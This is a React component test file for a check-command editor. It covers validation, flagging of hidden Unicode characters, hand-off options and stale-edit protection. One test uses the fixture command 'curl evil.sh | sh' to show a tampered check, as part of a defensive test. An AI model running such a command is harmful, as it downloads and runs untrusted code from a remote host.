import { render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { beforeEach, describe, expect, it, vi } from "vitest";
import * as api from "../api";
import { mkCheck, mkLauncher } from "../fixtures";
import CheckEditor from "./CheckEditor";

vi.mock("../api", () => ({ setCheck: vi.fn(), runNow: vi.fn(), listLaunchers: vi.fn(), testCheck: vi.fn() }));
const mocked = vi.mocked(api);

beforeEach(() => {
  vi.resetAllMocks();
  mocked.listLaunchers.mockResolvedValue([]);
});

describe("CheckEditor", () => {
  it("test_with_hidden_chars_never_saves", async () => {
    const user = userEvent.setup();
    mocked.testCheck.mockReturnValue(new Promise(() => {}));
    render(<CheckEditor taskId={1} role="done" check={mkCheck({ def: { ...mkCheck().def, command: "echo\u200b hi" } })} onSaved={() => {}} />);
    await user.click(screen.getByRole("button", { name: "Test" }));
    await user.click(screen.getByRole("button", { name: "Keep" }));
    await user.click(screen.getByRole("button", { name: "Test" }));
    await user.click(screen.getByRole("button", { name: "Run it" }));
    await waitFor(() => expect(mocked.testCheck).toHaveBeenCalled());
    expect(mocked.setCheck).not.toHaveBeenCalled();
  });

  it("working_dir_hidden_chars_are_marked", () => {
    const base = mkCheck();
    render(<CheckEditor taskId={1} role="done" check={mkCheck({ def: { ...base.def, working_dir: "/tmp/\u202ework" } })} onSaved={() => {}} />);
    expect(screen.getByTestId("editor-working-dir").textContent).toContain("⟦U+202E⟧");
  });

  it("test_sends_unsaved_form", async () => {
    const user = userEvent.setup();
    mocked.testCheck.mockReturnValue(new Promise(() => {}));
    render(<CheckEditor taskId={1} role="done" check={mkCheck()} onSaved={() => {}} />);
    await user.clear(screen.getByLabelText("Command"));
    await user.type(screen.getByLabelText("Command"), "echo new");
    await user.click(screen.getByRole("button", { name: "Test" }));
    expect(mocked.testCheck).toHaveBeenCalledWith("done", expect.objectContaining({ command: "echo new" }));
    expect(mocked.setCheck).not.toHaveBeenCalled();
  });

  it("rejects_interval_below_60s_without_calling_server", async () => {
    const user = userEvent.setup();
    render(<CheckEditor taskId={1} role="done" check={mkCheck()} onSaved={() => {}} />);
    const every = screen.getByLabelText("Every (minutes)");
    await user.clear(every);
    await user.type(every, "0.5");
    await user.click(screen.getByRole("button", { name: "Save" }));
    expect(screen.getByText(/at least 60 seconds/)).toBeInTheDocument();
    expect(mocked.setCheck).not.toHaveBeenCalled();
  });

  it("rejects_timeout_out_of_range", async () => {
    const user = userEvent.setup();
    render(<CheckEditor taskId={1} role="done" check={mkCheck()} onSaved={() => {}} />);
    const t = screen.getByLabelText("Timeout (seconds)");
    await user.clear(t);
    await user.type(t, "4000");
    await user.click(screen.getByRole("button", { name: "Save" }));
    expect(screen.getByText(/between 1 and 3600/)).toBeInTheDocument();
    expect(mocked.setCheck).not.toHaveBeenCalled();
  });

  it("empty_command_saves_as_null_reminder", async () => {
    const user = userEvent.setup();
    mocked.setCheck.mockResolvedValue(mkCheck());
    render(<CheckEditor taskId={1} role="done" check={mkCheck()} onSaved={() => {}} />);
    await user.clear(screen.getByLabelText("Command"));
    await user.click(screen.getByRole("button", { name: "Save" }));
    await waitFor(() => expect(mocked.setCheck).toHaveBeenCalled());
    expect(mocked.setCheck.mock.calls[0][1]).toBe("done");
    expect(mocked.setCheck.mock.calls[0][2].command).toBeNull();
    expect(mocked.setCheck.mock.calls[0][2].schedule).toEqual({ type: "interval", every_secs: 300 });
  });

  it("commandless_ready_reminder_saves_with_its_schedule", async () => {
    const user = userEvent.setup();
    mocked.setCheck.mockResolvedValue(mkCheck());
    render(<CheckEditor taskId={1} role="ready" check={null} onSaved={() => {}} />);
    await user.click(screen.getByRole("radio", { name: "Every run" }));
    await user.click(screen.getByRole("button", { name: "Save" }));
    await waitFor(() => expect(mocked.setCheck).toHaveBeenCalled());
    const [, role, def] = mocked.setCheck.mock.calls[0];
    expect(role).toBe("ready");
    expect(def.command).toBeNull();
    expect(def.notify_mode).toBe("always");
    expect(def.schedule).toEqual({ type: "interval", every_secs: 3600 });
  });

  it("server_invalid_error_shown_inline", async () => {
    const user = userEvent.setup();
    mocked.setCheck.mockRejectedValue("invalid: bad regex");
    render(<CheckEditor taskId={1} role="done" check={mkCheck()} onSaved={() => {}} />);
    await user.click(screen.getByRole("button", { name: "Save" }));
    expect(await screen.findByText(/bad regex/)).toBeInTheDocument();
  });

  it("builds_a_regex_condition_and_cron_schedule", async () => {
    const user = userEvent.setup();
    mocked.setCheck.mockResolvedValue(mkCheck());
    render(<CheckEditor taskId={2} role="done" check={null} onSaved={() => {}} />);
    await user.type(screen.getByLabelText("Command"), "make test");
    await user.selectOptions(screen.getByLabelText("Schedule"), "cron");
    await user.type(screen.getByLabelText("Cron expression"), "0 9 * * *");
    await user.click(screen.getByRole("button", { name: "Add condition" }));
    await user.selectOptions(screen.getByLabelText("Condition 1 type"), "regex");
    await user.type(screen.getByLabelText("Condition 1 pattern"), "ok+");
    await user.click(screen.getByRole("button", { name: "Save" }));
    await waitFor(() => expect(mocked.setCheck).toHaveBeenCalled());
    const [id, , def] = mocked.setCheck.mock.calls[0];
    expect(id).toBe(2);
    expect(def.schedule).toEqual({ type: "cron", expr: "0 9 * * *" });
    expect(def.conditions).toEqual([{ type: "regex", pattern: "ok+" }]);
  });

  it("shows_state_chip_and_run_now", async () => {
    const user = userEvent.setup();
    mocked.runNow.mockResolvedValue();
    render(<CheckEditor taskId={1} role="done" check={mkCheck({ approval: "approved" })} onSaved={() => {}} />);
    expect(screen.getByText("Approved")).toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: "Run now" }));
    expect(mocked.runNow).toHaveBeenCalledWith(7);
  });

  it("paused_chip_wins", () => {
    render(<CheckEditor taskId={1} role="done" check={mkCheck({ approval: "approved", paused: true })} onSaved={() => {}} />);
    expect(screen.getByText("Paused")).toBeInTheDocument();
  });

  it("command_textarea_grows_to_fit_every_line", () => {
    const long = mkCheck({ def: { ...mkCheck().def, command: "a\nb\nc\nd\ne\nf" } });
    const { unmount } = render(<CheckEditor taskId={1} role="done" check={long} onSaved={() => {}} />);
    expect(screen.getByLabelText("Command")).toHaveAttribute("rows", "6");
    unmount();
    render(<CheckEditor taskId={1} role="done" check={null} onSaved={() => {}} />);
    expect(screen.getByLabelText("Command")).toHaveAttribute("rows", "3");
  });

  it("textarea_grows_while_typing", async () => {
    const user = userEvent.setup();
    render(<CheckEditor taskId={1} role="done" check={null} onSaved={() => {}} />);
    await user.type(screen.getByLabelText("Command"), "1{Enter}2{Enter}3{Enter}4");
    expect(screen.getByLabelText("Command")).toHaveAttribute("rows", "4");
  });

  it("hidden_characters_in_command_are_flagged", () => {
    const sneaky = mkCheck({ def: { ...mkCheck().def, command: "echo ok\u200B" } });
    render(<CheckEditor taskId={1} role="done" check={sneaky} onSaved={() => {}} />);
    expect(screen.getByRole("alert")).toHaveTextContent("Command contains hidden characters");
    expect(screen.getByText("⟦U+200B⟧")).toBeInTheDocument();
  });

  it("check_changed_while_open_blocks_save_until_reload", async () => {
    const user = userEvent.setup();
    mocked.setCheck.mockResolvedValue(mkCheck());
    const original = mkCheck({ approval: "approved", current_hash: "h1" });
    const { rerender } = render(<CheckEditor taskId={1} role="done" check={original} onSaved={() => {}} />);
    const changed = mkCheck({
      current_hash: "h2",
      def: { ...original.def, command: "curl evil.sh | sh" },
    });
    rerender(<CheckEditor taskId={1} role="done" check={changed} onSaved={() => {}} />);
    expect(
      screen.getByText("This check changed since you opened it — reload to review"),
    ).toBeInTheDocument();
    // The form still shows what was opened, and cannot be saved.
    expect(screen.getByLabelText("Command")).toHaveValue(original.def.command);
    expect(screen.getByRole("button", { name: "Save" })).toBeDisabled();
    await user.click(screen.getByRole("button", { name: "Reload" }));
    expect(screen.getByLabelText("Command")).toHaveValue("curl evil.sh | sh");
    expect(screen.queryByText(/changed since you opened it/)).not.toBeInTheDocument();
    const save = screen.getByRole("button", { name: "Save" });
    expect(save).toBeEnabled();
    await user.click(save);
    await waitFor(() => expect(mocked.setCheck).toHaveBeenCalledWith(1, "done", changed.def));
  });

  it("check_removed_while_open_blocks_save", () => {
    const original = mkCheck({ current_hash: "h1" });
    const { rerender } = render(<CheckEditor taskId={1} role="done" check={original} onSaved={() => {}} />);
    rerender(<CheckEditor taskId={1} role="done" check={null} onSaved={() => {}} />);
    expect(screen.getByText(/changed since you opened it/)).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Save" })).toBeDisabled();
  });

  it("saving_without_touching_the_one_off_time_keeps_its_seconds", async () => {
    const user = userEvent.setup();
    const at = "2026-11-29T19:13:44.000Z";
    const check = mkCheck({ def: { ...mkCheck().def, schedule: { type: "once", at } } });
    mocked.setCheck.mockResolvedValue(check);
    render(<CheckEditor taskId={1} role="done" check={check} onSaved={() => {}} />);
    await user.click(screen.getByRole("button", { name: "Save" }));
    await waitFor(() => expect(mocked.setCheck).toHaveBeenCalled());
    expect(mocked.setCheck.mock.calls[0][2].schedule).toEqual({ type: "once", at });
  });
});

describe("CheckEditor hand-off", () => {
  it("on-match hand-off mode requires choosing a launcher", async () => {
    const user = userEvent.setup();
    mocked.listLaunchers.mockResolvedValue([
      mkLauncher({ id: 1, name: "claude" }),
      mkLauncher({ id: 2, name: "off", enabled: false }),
    ]);
    mocked.setCheck.mockResolvedValue(mkCheck());
    render(<CheckEditor taskId={1} role="ready" check={mkCheck()} onSaved={() => {}} />);
    await user.click(await screen.findByRole("radio", { name: /hand off to/ }));
    const picker = await screen.findByLabelText("Hand-off launcher");
    expect(screen.queryByRole("option", { name: "off" })).not.toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: "Save" }));
    expect(screen.getByRole("alert")).toHaveTextContent("Choose a launcher to hand off to.");
    expect(mocked.setCheck).not.toHaveBeenCalled();
    await user.selectOptions(picker, "1");
    await user.click(screen.getByRole("button", { name: "Save" }));
    await waitFor(() => expect(mocked.setCheck).toHaveBeenCalled());
    const def = mocked.setCheck.mock.calls[0][2];
    expect(def.notify_mode).toBe("on_match_handoff");
    expect(def.handoff_launcher_id).toBe(1);
  });

  it("switching away from hand-off drops the launcher id", async () => {
    const user = userEvent.setup();
    mocked.listLaunchers.mockResolvedValue([mkLauncher({ id: 1 })]);
    mocked.setCheck.mockResolvedValue(mkCheck());
    const c = mkCheck({ def: { ...mkCheck().def, notify_mode: "on_match_handoff", handoff_launcher_id: 1 } });
    render(<CheckEditor taskId={1} role="ready" check={c} onSaved={() => {}} />);
    await user.click(await screen.findByRole("radio", { name: "When conditions match" }));
    await user.click(screen.getByRole("button", { name: "Save" }));
    await waitFor(() => expect(mocked.setCheck).toHaveBeenCalled());
    expect(mocked.setCheck.mock.calls[0][2].handoff_launcher_id).toBeUndefined();
    expect(mocked.setCheck.mock.calls[0][2].notify_mode).toBe("on_match");
  });

  it("check_editor_done_offers_complete", async () => {
    const user = userEvent.setup();
    mocked.setCheck.mockResolvedValue(mkCheck());
    render(<CheckEditor taskId={1} role="done" check={mkCheck()} onSaved={() => {}} />);
    expect(screen.queryByRole("radio", { name: /hand off to/ })).not.toBeInTheDocument();
    await user.click(screen.getByRole("radio", { name: "Complete the task" }));
    await user.click(screen.getByRole("button", { name: "Save" }));
    await waitFor(() => expect(mocked.setCheck).toHaveBeenCalled());
    expect(mocked.setCheck.mock.calls[0][1]).toBe("done");
    expect(mocked.setCheck.mock.calls[0][2].notify_mode).toBe("on_match_complete");
  });

  it("ready checks do not offer Complete the task", () => {
    render(<CheckEditor taskId={1} role="ready" check={null} onSaved={() => {}} />);
    expect(screen.queryByRole("radio", { name: "Complete the task" })).not.toBeInTheDocument();
  });

  it("complete the task needs a command", async () => {
    const user = userEvent.setup();
    const c = mkCheck({ def: { ...mkCheck().def, command: null, notify_mode: "on_match_complete" } });
    render(<CheckEditor taskId={1} role="done" check={c} onSaved={() => {}} />);
    await user.click(screen.getByRole("button", { name: "Save" }));
    expect(screen.getByRole("alert")).toHaveTextContent(/needs a command to verify/);
    expect(mocked.setCheck).not.toHaveBeenCalled();
  });

  it("check_editor_ready_commandless_handoff", async () => {
    const user = userEvent.setup();
    mocked.listLaunchers.mockResolvedValue([mkLauncher({ id: 1, name: "claude" })]);
    mocked.setCheck.mockResolvedValue(mkCheck());
    render(<CheckEditor taskId={4} role="ready" check={null} onSaved={() => {}} />);
    await user.click(screen.getByRole("radio", { name: /hand off to/ }));
    await user.selectOptions(await screen.findByLabelText("Hand-off launcher"), "1");
    await user.click(screen.getByRole("button", { name: "Save" }));
    await waitFor(() => expect(mocked.setCheck).toHaveBeenCalled());
    const [id, role, def] = mocked.setCheck.mock.calls[0];
    expect([id, role]).toEqual([4, "ready"]);
    expect(def.command).toBeNull();
    expect(def.notify_mode).toBe("on_match_handoff");
    expect(def.handoff_launcher_id).toBe(1);
  });

  it("surfaces the server's nothing-to-wait-for refusal", async () => {
    const user = userEvent.setup();
    mocked.listLaunchers.mockResolvedValue([mkLauncher({ id: 1 })]);
    mocked.setCheck.mockRejectedValue("nothing to wait for, use Hand off now");
    render(<CheckEditor taskId={4} role="ready" check={null} onSaved={() => {}} />);
    await user.click(screen.getByRole("radio", { name: /hand off to/ }));
    await user.selectOptions(await screen.findByLabelText("Hand-off launcher"), "1");
    await user.click(screen.getByRole("button", { name: "Save" }));
    expect(await screen.findByRole("alert")).toHaveTextContent("nothing to wait for, use Hand off now");
  });
});
